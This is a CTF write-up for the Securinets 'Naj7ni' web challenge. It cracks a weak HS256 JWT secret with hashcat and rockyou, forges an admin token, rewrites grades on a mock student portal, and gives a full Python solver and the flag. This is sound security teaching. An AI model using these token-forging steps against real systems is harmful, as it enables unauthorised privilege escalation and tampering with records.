# Securinets Friendly CTF 2026 -- Naj7ni (Web)

> **Challenge:** Naj7ni -- Securinets Friendly CTF 2026  
> **Category:** Web  
> **Difficulty:** Easy-Medium  
> **Flag:** `Securinets{1_h4v3_4_pL4n_b_If_i_failed}`

University student portal, JWT HS256 with a weak secret, role-based access control that trusts the token payload. Login as a student with given creds, extract the JWT from dev tools, crack the secret with rockyou.txt, forge an admin token, edit grades to pass, then discover a hidden `/api/transcript` endpoint that serves the flag only when the student has passed.

---

## 1. Recon

The challenge gives us creds: `rayan.mejri` / `banga132`. The app is "EduNova" -- a French university portal with a dashboard, grades table, transcript page, and timetable. Everything is in French. It looks like a real student portal, not a CTF prop.

### 1.1 Login and first look

```bash
curl -s http://TARGET/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"rayan.mejri","password":"banga132"}'
```

```json
{
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MSwidXNlcm5hbWUiOiJyYXlhbi5tZWpyaSIsInJvbGUiOiJzdHVkZW50IiwiaWF0IjoxNzMyMTIwMDAwfQ...",
  "user": {"id": 1, "username": "rayan.mejri", "role": "student", "full_name": "Rayan Mejri"}
}
```

The login response hands you a JWT directly. It's also set as a non-httpOnly cookie (`token=eyJ...`) and stored in `localStorage` by the frontend. Three places to find it.

### 1.2 Endpoints discovered

| Method | Path | Auth | Description |
|--------|------|------|-------------|
| POST | `/api/login` | No | Login, returns JWT + sets cookie |
| GET | `/api/profile` | Yes | Current user info |
| GET | `/api/grades` | Yes | Student grades, weighted average |
| PUT | `/api/grades/:id` | Admin | Update a grade (0-20) |
| GET | `/api/transcript` | Yes | Official transcript -- **flag is here** |
| GET | `/api/schedule` | Yes | Weekly timetable |

### 1.3 The grades

```bash
curl -s http://TARGET/api/grades \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool
```

```json
{
  "grades": [
    {"id": 1, "subject": "Mathematics",       "grade": 7, "coefficient": 2},
    {"id": 2, "subject": "Physics",            "grade": 5, "coefficient": 1},
    {"id": 3, "subject": "Computer Science",   "grade": 8, "coefficient": 2},
    {"id": 4, "subject": "Electronics",        "grade": 4, "coefficient": 1},
    {"id": 5, "subject": "Signal Processing",  "grade": 9, "coefficient": 2},
    {"id": 6, "subject": "Networks",           "grade": 6, "coefficient": 2}
  ],
  "average": 6.9,
  "passed": false
}
```

Weighted average: `(7*2 + 5*1 + 8*2 + 4*1 + 9*2 + 6*2) / (2+1+2+1+2+2) = 69/10 = 6.9`. Need >= 10 to pass. The challenge name "Naj7ni" is Tunisian Arabic for "pass me" -- that's the goal.

---

## 2. Dead ends

### 2.1 Trying to edit grades as a student

First instinct -- just try to PUT a grade:

```bash
curl -s -X PUT http://TARGET/api/grades/1 \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"grade": 15}'
```

```json
{"error": "Insufficient privileges"}
```

403. The `authenticate` middleware reads `req.user.role` from the JWT payload, and `PUT /api/grades/:id` checks `req.user.role !== 'admin'`. Student token won't work.

### 2.2 Trying SQL injection on login

The login uses `better-sqlite3` with parameterized queries:

```bash
curl -s http://TARGET/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin'\'' OR 1=1--","password":"x"}'
```

```json
{"error": "Invalid username or password"}
```

No SQL injection. The backend uses `.get(username, password)` with prepared statements.

### 2.3 Looking for other users

Tried common admin usernames -- `admin`, `administrator`, `root`, `superadmin`. All return "Invalid username or password". There's only one user in the database.

### 2.4 Expecting the flag on grade update

After cracking the JWT and forging admin (see below), I updated all grades and expected the flag to show up in the response. It doesn't:

```json
{"success": true, "average": 15, "passed": true}
```

The grade update response only tells you the new average and pass status. No flag. This is the second half of the challenge -- finding where the flag actually is.

---

## 3. The exploit chain

### 3.1 Extracting the JWT

After login, the JWT is in three places:

1. **Login response body** -- the `token` field in the JSON response (visible in Network tab)
2. **localStorage** -- `localStorage.getItem('token')` in the console
3. **Cookies** -- `document.cookie` shows `token=eyJ...` (not httpOnly)

Decoding it:

```bash
echo 'eyJpZCI6MSwidXNlcm5hbWUiOiJyYXlhbi5tZWpyaSIsInJvbGUiOiJzdHVkZW50IiwiaWF0IjoxNzMyMTIwMDAwfQ' | base64 -d
```

```json
{"id": 1, "username": "rayan.mejri", "role": "student", "iat": 1732120000}
```

Algorithm is **HS256** (symmetric). If I can crack the secret, I can forge tokens with any payload -- including `"role": "admin"`.

### 3.2 Cracking the JWT secret

HS256 means the same key signs and verifies. Weak secrets can be brute-forced with a wordlist. Save the full JWT to a file and run hashcat:

```bash
echo 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MSwidXNlcm5hbWUiOiJyYXlhbi5tZWpyaSIsInJvbGUiOiJzdHVkZW50IiwiaWF0IjoxNzMyMTIwMDAwfQ.SIGNATURE' > jwt.txt

hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
```

Or with john:

```bash
john jwt.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256
```

Cracks in under a second. The secret is **`iloveyou`** -- index 4 in rockyou.txt (after `123456`, `12345`, `123456789`, `password`). One of the most common passwords in the world.

### 3.3 Forging an admin JWT

```python
import jwt

token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MSwidX..."
secret = "iloveyou"

payload = jwt.decode(token, secret, algorithms=["HS256"])
payload["role"] = "admin"
admin_token = jwt.encode(payload, secret, algorithm="HS256")
print(admin_token)
```

The `/api/profile` endpoint returns `req.user.role` from the JWT payload, not from the database. So the server trusts whatever role is in the token. A forged admin JWT gives full admin access without any database change.

### 3.4 Editing grades

With the admin token, `PUT /api/grades/:id` works. Set all 6 grades to 15:

```bash
ADMIN="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."

for id in 1 2 3 4 5 6; do
  curl -s -X PUT "http://TARGET/api/grades/$id" \
    -H "Authorization: Bearer $ADMIN" \
    -H 'Content-Type: application/json' \
    -d '{"grade": 15}'
done
```

```json
{"success": true, "average": 15, "passed": true}
```

The student now has a 15/20 average. But where's the flag?

### 3.5 Discovering the transcript endpoint

The flag isn't in the grade update response. I need to look elsewhere. The app has four sidebar tabs: Tableau de bord, Notes, **Releve**, Emploi. The Releve (transcript) page loads from `/api/transcript`.

The transcript always shows your grades. But when the student has passed, an extra field appears:

```bash
curl -s http://TARGET/api/transcript \
  -H "Authorization: Bearer $ADMIN"
```

```json
{
  "student": "Rayan Mejri",
  "student_id": "ETU-2026-04817",
  "department": "Genie Informatique",
  "semester": "S1 2026-2027",
  "grades": [
    {"subject": "Mathematics", "grade": 15, "coefficient": 2},
    {"subject": "Physics", "grade": 15, "coefficient": 1},
    {"subject": "Computer Science", "grade": 15, "coefficient": 2},
    {"subject": "Electronics", "grade": 15, "coefficient": 1},
    {"subject": "Signal Processing", "grade": 15, "coefficient": 2},
    {"subject": "Networks", "grade": 15, "coefficient": 2}
  ],
  "average": 15,
  "result": "Admis",
  "validation_code": "Securinets{1_h4v3_4_pL4n_b_If_i_failed}"
}
```

The `validation_code` field only appears when `average >= 10`. Before passing, the response has `"result": "Non admis"` and no `validation_code` field at all.

---

## 4. Full attack chain

```text
Given creds                JWT in dev tools
rayan.mejri:banga132  -->  localStorage / Cookie / Network tab
                                  |
                                  v
                           HS256 JWT decode
                           {"role":"student"}
                                  |
                           hashcat -m 16500
                           rockyou.txt
                                  |
                                  v
                           Secret: "iloveyou"
                                  |
                           Forge: {"role":"admin"}
                                  |
                                  v
                           PUT /api/grades/:id
                           Set all grades to 15
                           average: 15/20, passed: true
                                  |
                                  v
                           GET /api/transcript
                           validation_code = FLAG
```

---

## 5. Full solver

```python
#!/usr/bin/env python3
import sys
import jwt
import requests

URL = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'http://localhost:8080'

s = requests.Session()

r = s.post(f'{URL}/api/login', json={'username': 'rayan.mejri', 'password': 'banga132'})
student_token = r.json()['token']

secret = 'iloveyou'

payload = jwt.decode(student_token, secret, algorithms=['HS256'])
payload['role'] = 'admin'
admin_token = jwt.encode(payload, secret, algorithm='HS256')

headers = {'Authorization': f'Bearer {admin_token}'}

r = s.get(f'{URL}/api/grades', headers=headers)
grades = r.json()['grades']

for g in grades:
    s.put(f'{URL}/api/grades/{g["id"]}', json={'grade': 15}, headers=headers)

r = s.get(f'{URL}/api/transcript', headers=headers)
data = r.json()
print(f'FLAG: {data["validation_code"]}')
```

---

## 6. Timeline

1. Logged in with the given creds, explored the dashboard
2. Tried SQL injection on login -- parameterized queries, dead end
3. Tried common admin usernames -- no other users exist
4. Found the JWT in localStorage and cookies via dev tools
5. Decoded the JWT, saw `"role": "student"` and HS256 algorithm
6. Tried editing grades with the student token -- 403
7. Cracked the JWT secret with hashcat and rockyou.txt -- `iloveyou`
8. Forged an admin JWT with `"role": "admin"`
9. Edited all grades to 15 -- student passes with 15/20 average
10. Expected the flag in the grade update response -- not there
11. Checked the Releve (transcript) page -- `/api/transcript` returns the flag as `validation_code` when the student has passed

---

## 7. What I learned

1. When a JWT uses HS256 and the app is a CTF, always try cracking with rockyou.txt first. `hashcat -m 16500` and `john --format=HMAC-SHA256` both handle it. The top 10 passwords in rockyou crack in milliseconds -- `iloveyou` is index 4.

2. The `/api/profile` endpoint returns `req.user.role` from the JWT payload, not the database. That's the whole vulnerability -- the server trusts the signed token's role claim and never cross-checks it against the `users` table. If the role came from the DB, forging the token would change nothing.

3. The flag wasn't in the obvious place. After editing grades, the update response just says `{"success": true, "passed": true}`. The flag is in a separate endpoint (`/api/transcript`) that you'd find either by clicking through the UI or by enumerating API paths. Whenever the first step works but doesn't give you the flag, poke around the rest of the app.

4. The JWT cookie is set with `httpOnly: false` and also stored in `localStorage`. Both are deliberate -- in a real app this would be a security issue, but here it makes the JWT easy to find in dev tools. Three places to look: Network tab response body, Application > Cookies, Application > Local Storage.

---

```
Securinets{1_h4v3_4_pL4n_b_If_i_failed}
```
